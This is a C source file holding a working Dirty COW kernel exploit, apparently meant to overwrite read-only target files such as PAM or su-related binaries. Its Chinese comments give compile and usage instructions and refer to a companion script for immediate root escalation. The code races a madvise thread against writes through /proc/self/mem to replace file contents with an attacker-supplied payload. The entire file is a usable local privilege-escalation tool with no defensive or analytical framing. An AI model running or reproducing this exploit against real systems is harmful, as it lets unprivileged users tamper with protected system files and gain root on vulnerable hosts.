#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <stdint.h>

/* Dirty COW 纯覆盖版（不改执行流程）。
 * 只在需要「先改文件、后面再手动操作」时用；要立刻提权请用 scripts/cowexec.c ——
 * 它把检测和 su 锁在同一进程里，避免 page cache 被回收后内容退回磁盘原值。
 *
 * 编译: gcc -std=gnu99 -pthread -O2 -o cowpam cowpam.c
 * 用法: ./cowpam <target> <payload-file>
 * 返回: 0=命中 2=未命中
 */

static void *map_base;
static int fdin;
static unsigned char *payload;
static size_t paylen;
static volatile int stop_flag = 0;

static void *madvise_thread(void *arg) {
    while (!stop_flag) madvise((char *)map_base, 4096, MADV_DONTNEED);
    return NULL;
}

static void *write_thread(void *arg) {
    int fm = open("/proc/self/mem", O_RDWR);
    if (fm < 0) return NULL;
    while (!stop_flag) {
        lseek(fm, (off_t)(uintptr_t)map_base, SEEK_SET);
        write(fm, payload, paylen);
    }
    return NULL;
}

int main(int argc, char **argv) {
    if (argc < 3) { fprintf(stderr, "usage: %s <target> <payloadfile>\n", argv[0]); return 1; }
    const char *target = argv[1];

    FILE *fp = fopen(argv[2], "rb");
    if (!fp) { perror("payload"); return 1; }
    fseek(fp, 0, SEEK_END); paylen = ftell(fp); fseek(fp, 0, SEEK_SET);
    payload = malloc(paylen + 1);
    if (fread(payload, 1, paylen, fp) != paylen) { perror("read"); return 1; }
    fclose(fp);
    if (paylen > 4096) { fprintf(stderr, "payload too big\n"); return 1; }

    fdin = open(target, O_RDONLY);
    if (fdin < 0) { perror("open target"); return 1; }
    struct stat st;
    if (fstat(fdin, &st) < 0) { perror("fstat"); return 1; }
    fprintf(stderr, "[*] target=%s size=%ld payload=%zu\n", target, (long)st.st_size, paylen);

    map_base = mmap(NULL, 4096, PROT_READ, MAP_PRIVATE, fdin, 0);
    if (map_base == MAP_FAILED) { perror("mmap"); return 1; }

    pthread_t p1, p2;
    pthread_create(&p1, NULL, madvise_thread, NULL);
    pthread_create(&p2, NULL, write_thread, NULL);

    unsigned char buf[4096];
    int changed = 0;
    int i;
    for (i = 0; i < 1200; i++) {
        usleep(100000);
        if (memcmp((const void *)map_base, payload, paylen) == 0) { changed = 1; break; }
    }
    stop_flag = 1;
    pthread_join(p1, NULL);
    pthread_join(p2, NULL);
    fprintf(stderr, "[*] done changed=%d\n", changed);
    return changed ? 0 : 2;
}
